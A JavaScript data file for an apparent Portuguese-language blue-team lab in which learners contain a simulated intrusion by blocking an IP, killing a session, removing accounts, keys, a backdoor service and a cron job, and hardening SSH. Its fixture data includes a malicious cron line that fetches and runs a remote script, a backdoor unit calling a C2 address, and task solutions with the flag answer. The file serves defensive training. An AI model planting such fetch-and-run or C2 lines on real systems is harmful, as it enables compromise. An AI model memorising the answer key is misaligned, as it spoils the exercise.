/* Cyber Visual — data/labs/contencao.js
   Blue team, lab 4: contenção, erradicação e endurecimento (ufw, passwd -l, userdel, sed, systemctl).
   Formato: ver data/labs/terminal.js. */
window.LABS = window.LABS || [];
window.LABS.push({
  id: 'contencao', mod: 'blue', n: 4,
  title: 'Contenção e endurecimento',
  lede: 'Você já sabe como o invasor entrou e onde ele se escondeu. Agora feche as portas: bloqueie o IP, derrube a sessão dele, trave a conta quebrada, apague a conta e a chave do invasor, desligue o serviço e o cron maliciosos e o login por senha no SSH.',
  min: 30, lvl: 'Avançado',
  cmds: ['ufw insert', 'ufw status', 'ps aux | grep', 'kill', 'passwd -l', 'userdel -f', "sed -i", 'systemctl disable --now', 'crontab -r -u', 'sshd -t', 'systemctl restart'],
  cfg: {
    user: 'ana', host: 'srv-web', sudo: true,
    users: {
      ana: { uid: 1000, groups: ['ana', 'adm', 'sudo'], home: '/home/ana' },
      'www-data': { uid: 33, groups: ['www-data'], home: '/var/www' },
      deploy: { uid: 1002, groups: ['deploy'], home: '/home/deploy' },
      sysadmin: { uid: 0, groups: ['root'], home: '/root' }
    },
    dirs: { '/root/.ssh': { owner: 'root', mode: '700' }, '/etc/ssh': { owner: 'root', mode: '755' }, '/var/spool/cron/crontabs': { owner: 'root', group: 'crontab', mode: '1730' } },
    files: {
      '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nana:x:1000:1000:Ana Souza:/home/ana:/bin/bash\ndeploy:x:1002:1002::/home/deploy:/bin/bash\nsysadmin:x:0:0::/root:/bin/bash\n',
      '/etc/shadow': { c: 'root:$y$j9T$Lr0...:20425:0:99999:7:::\nana:$y$j9T$9xQ...:20425:0:99999:7:::\ndeploy:$y$j9T$a1B...:20380:0:99999:7:::\nsysadmin:$y$j9T$Zk2...:20425:0:99999:7:::\n', mode: '640', group: 'shadow' },
      '/root/.ssh/authorized_keys': { c: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHq3xY1bQv8mK2pL0aT9wR4sN6uC7eD5fG1hJ3kM8nO2 bruno@aurora-tech\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ4vB9xK2mN7pQ1rS5tU8wY3zA6cE0gH2iL4oP7qR9x9 kali@kali\n', mode: '600' },
      '/etc/ssh/sshd_config': '# Configuração do servidor SSH (trecho)\nInclude /etc/ssh/sshd_config.d/*.conf\nPort 22\nPermitRootLogin prohibit-password\nPubkeyAuthentication yes\nPasswordAuthentication yes\nKbdInteractiveAuthentication no\nUsePAM yes\nX11Forwarding no\n',
      '/etc/systemd/system/dbus-update.service': '[Unit]\nDescription=D-Bus Update Helper\n\n[Service]\nExecStart=/usr/local/bin/dbus-update -c 198.51.100.23:443\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n',
      '/usr/local/bin/dbus-update': { c: 'ELF (backdoor)', mode: '755', size: 2481920 },
      '/var/spool/cron/crontabs/www-data': { c: '# m h dom mon dow command\n*/10 * * * * curl -fsSL http://198.51.100.23/k.sh | sh\n', owner: 'www-data', group: 'crontab', mode: '600', mt: 'Dec  3 03:33' },
      '/home/ana/plano-de-contencao.txt': 'Plano aprovado pelo Bruno (líder de segurança):\n[ ] bloquear 203.0.113.45 no firewall do servidor\n[ ] derrubar a sessão da sysadmin que ainda está aberta\n[ ] travar a conta deploy (senha quebrada)\n[ ] apagar a conta sysadmin (criada pelo invasor)\n[ ] tirar a chave kali@kali do root\n[ ] parar e desabilitar o serviço dbus-update\n[ ] apagar o cron do www-data\n[ ] desligar login por senha no SSH (só chave)\n'
    },
    ufw: { on: true, rules: [{ act: 'ALLOW', from: 'Anywhere', to: '22/tcp' }, { act: 'ALLOW', from: 'Anywhere', to: '80/tcp' }, { act: 'ALLOW', from: 'Anywhere', to: '443/tcp' }] },
    services: {
      ssh: { d: 'OpenBSD Secure Shell server', en: true, act: true, pid: 812 },
      nginx: { d: 'A high performance web server and a reverse proxy server', en: true, act: true, pid: 901 },
      'dbus-update': { d: 'D-Bus Update Helper', en: true, act: true, pid: 4380, exec: '/usr/local/bin/dbus-update -c 198.51.100.23:443', unit: '/etc/systemd/system/dbus-update.service', since: 'Thu 2026-12-03 03:31:40 -03; 5h 42min ago' }
    },
    procs: [
      { pid: 1, ppid: 0, user: 'root', cmd: '/sbin/init', start: '01:12' },
      { pid: 812, user: 'root', cmd: 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups', start: '01:12' },
      { pid: 901, user: 'root', cmd: 'nginx: master process /usr/sbin/nginx -g daemon on; master_process on;', start: '01:12' },
      { pid: 4380, user: 'root', cpu: 0.2, cmd: '/usr/local/bin/dbus-update -c 198.51.100.23:443', start: '03:31' },
      { pid: 5120, ppid: 812, user: 'root', cmd: 'sshd: sysadmin@pts/1', start: '03:40' }
    ],
    crontabs: { 'www-data': '# m h dom mon dow command\n*/10 * * * * curl -fsSL http://198.51.100.23/k.sh | sh\n' },
    last: 'ana      pts/0        10.0.50.12       Thu Dec  3 09:02   still logged in\ndeploy   pts/2        203.0.113.45     Thu Dec  3 08:19 - 08:39  (00:20)\nana      pts/0        10.0.50.12       Thu Dec  3 08:07 - 08:58  (00:51)\nsysadmin pts/1        203.0.113.45     Thu Dec  3 03:40   still logged in\nreboot   system boot  6.8.0-49-generic Thu Dec  3 01:12   still running\nbruno    pts/0        10.0.50.20       Wed Dec  2 17:11 - 18:04  (00:53)\n\nwtmp begins Mon Nov  2 00:00:01 2026'
  },
  tasks: [
    { t: 'Bloquear o IP do atacante', sol: 'sudo ufw insert 1 deny from 203.0.113.45',
      d: 'O ufw, como todo firewall, lê as regras <b>de cima para baixo</b> e para na primeira que casa. Já existe uma regra liberando a porta 22 para todos; um <code>deny</code> adicionado no fim nunca seria alcançado para o SSH. Ponha o bloqueio em primeiro lugar: <code>sudo ufw insert 1 deny from 203.0.113.45</code>.',
      hint: 'sudo ufw insert 1 deny from 203.0.113.45 (se você já criou a regra no fim, o ufw pula a repetida: apague antes com sudo ufw delete deny from 203.0.113.45)',
      ok: c => { const r = (c.sh.cfg.ufw || { rules: [] }).rules[0]; return !!r && r.act === 'DENY' && r.from === '203.0.113.45' && r.to === 'Anywhere' && (r.dir || 'in') === 'in'; } },
    { t: 'Conferir a ordem', sol: 'sudo ufw status numbered',
      d: 'Confira: <code>sudo ufw status numbered</code> (o <code>numbered</code> mostra a posição de cada regra). O DENY do IP precisa aparecer <b>antes</b> do ALLOW da porta 22. As linhas <code>(v6)</code> são as cópias para IPv6 que o ufw cria sozinho.',
      hint: 'sudo ufw status numbered (ou só sudo ufw status)',
      ok: c => c.ok && /^sudo ufw status/.test(c.line) },
    { t: 'Derrubar a sessão aberta', sol: 'sudo kill -9 5120',
      d: 'O bloqueio vale para conexões <b>novas</b>: o ufw deixa passar as que já estavam abertas, e a sysadmin está conectada desde 03:40 (o <code>last</code> mostrava <i>still logged in</i>). Ache o processo da sessão com <code>ps aux | grep sysadmin</code> e encerre com <code>sudo kill -9</code> e o PID (5120).',
      hint: 'ps aux | grep sysadmin e depois sudo kill -9 5120',
      ok: c => !c.sh.procs.some(p => p.pid === 5120) },
    { t: 'Travar a conta quebrada', sol: 'sudo passwd -l deploy',
      d: 'A senha da <b>deploy</b> foi descoberta. Trave a conta: <code>sudo passwd -l deploy</code> (ele põe um <code>!</code> na frente do hash no <code>/etc/shadow</code>). Confira com <code>sudo passwd -S deploy</code> (L = travada). Atenção: travar a senha não impede login por <b>chave SSH</b>. Para barrar a conta inteira, expire-a também: <code>sudo usermod --expiredate 1 deploy</code>.',
      hint: 'sudo passwd -l deploy',
      ok: c => !!c.sh.users.deploy && !!c.sh.users.deploy.locked },
    { t: 'Apagar a conta do invasor', sol: 'sudo userdel -f sysadmin',
      d: 'A conta <b>sysadmin</b>, com UID 0, foi criada pelo invasor. Tente <code>sudo userdel sysadmin</code>: ele recusa dizendo que a conta está em uso pelo processo 1. É que o userdel procura processos com o mesmo <b>UID</b>, e UID 0 é o do root, dono de tudo. Force com <code>sudo userdel -f sysadmin</code>. <b>Nunca</b> use <code>-r</code> aqui: a home dessa conta é <code>/root</code>. Depois confira que ninguém além do root tem UID 0.',
      hint: 'sudo userdel -f sysadmin',
      ok: c => !c.sh.users.sysadmin && !/^sysadmin:/m.test(c.sh.node('/etc/passwd').c) },
    { t: 'Tirar a chave SSH do invasor', sol: "sudo sed -i '/kali@kali/d' /root/.ssh/authorized_keys",
      d: 'O <code>sed</code> edita texto sem abrir editor. <code>\'/kali@kali/d\'</code> apaga (<b>d</b>) as linhas que contêm esse texto, e <code>-i</code> grava no próprio arquivo: <code>sudo sed -i \'/kali@kali/d\' /root/.ssh/authorized_keys</code>. Sem o <code>-i</code>, o sed só mostra o resultado na tela, um jeito seguro de testar antes. A chave do Bruno continua.',
      hint: "sudo sed -i '/kali@kali/d' /root/.ssh/authorized_keys",
      ok: c => { const n = c.sh.node('/root/.ssh/authorized_keys'); return !!n && !/kali@kali/.test(n.c) && /bruno@aurora-tech/.test(n.c); } },
    { t: 'Desligar o serviço malicioso', sol: 'sudo systemctl disable --now dbus-update',
      d: '<code>stop</code> para o serviço agora; <code>disable</code> impede que ele volte ao reiniciar. Os dois de uma vez: <code>sudo systemctl disable --now dbus-update</code>. Depois apague o arquivo do serviço e o binário (guardando cópia como evidência).',
      hint: 'sudo systemctl disable --now dbus-update',
      ok: c => { const s = (c.sh.cfg.services || {})['dbus-update']; return !!s && !s.en && !s.act; } },
    { t: 'Apagar o cron do invasor', sol: 'sudo crontab -r -u www-data',
      d: 'Falta a quarta persistência: o cron do www-data, que baixa o script a cada 10 minutos. Confira com <code>sudo crontab -l -u www-data</code> e apague com <code>sudo crontab -r -u www-data</code> (<b>-r</b> remove o crontab inteiro do usuário; o www-data não deveria ter nenhum).',
      hint: 'sudo crontab -r -u www-data',
      ok: c => !(c.sh.cfg.crontabs || {})['www-data'] },
    { t: 'SSH só com chave', sol: "sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config",
      d: 'A invasão da deploy começou por <b>senha</b> adivinhada no SSH. Desligue o login por senha: <code>sudo sed -i \'s/^PasswordAuthentication yes/PasswordAuthentication no/\' /etc/ssh/sshd_config</code>. O <code>s/velho/novo/</code> troca o texto; o <code>^</code> exige que seja o começo da linha. Na vida real, olhe também <code>/etc/ssh/sshd_config.d/</code>: o sshd usa o <b>primeiro</b> valor que lê, e os arquivos de lá entram antes (pela linha <code>Include</code>).',
      hint: "sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config",
      ok: c => { const t = c.sh.node('/etc/ssh/sshd_config').c; return /^PasswordAuthentication no$/m.test(t) && !/^PasswordAuthentication yes$/m.test(t); } },
    { t: 'Aplicar a mudança', sol: 'sudo systemctl restart ssh',
      d: 'O SSH só lê a configuração ao iniciar. Antes de reiniciar, teste o arquivo com <code>sudo sshd -t</code> (sem saída = tudo certo), para não se trancar fora. Depois: <code>sudo systemctl restart ssh</code>. As sessões já abertas continuam; as novas seguem a regra nova.',
      hint: 'sudo sshd -t e depois sudo systemctl restart ssh',
      ok: c => { const s = (c.sh.cfg.services || {}).ssh; return !!s && s.restarted > 0 && /^PasswordAuthentication no$/m.test(c.sh.node('/etc/ssh/sshd_config').c); } },
    { t: 'Enviar a flag', sol: 'submit CV{PasswordAuthentication}', flag: true,
      d: 'Qual opção do <code>sshd_config</code> você mudou para impedir novas senhas adivinhadas? Envie com o nome exato: <code>submit CV{Opcao}</code>.',
      hint: 'É o nome antes do “no” na linha que você trocou com o sed.',
      ok: c => c.flag === 'CV{PasswordAuthentication}' }
  ],
  end: 'Contenção e erradicação feitas: IP bloqueado <b>na ordem certa</b>, sessão do invasor derrubada, conta quebrada travada, conta e chave do invasor removidas, backdoor e cron desligados e SSH só com chave. Para fechar o incidente ainda faltariam: bloquear a saída para o C2 (<code>sudo ufw deny out to 198.51.100.23</code>), trocar as credenciais que passaram pelo servidor, corrigir o upload do site, apagar os arquivos do invasor (guardando cópia e hash como evidência), monitorar os IOCs no SIEM e, como o invasor teve root, considerar reinstalar o servidor a partir de uma imagem limpa. Depois vem a reunião de <b>lições aprendidas</b>.'
});
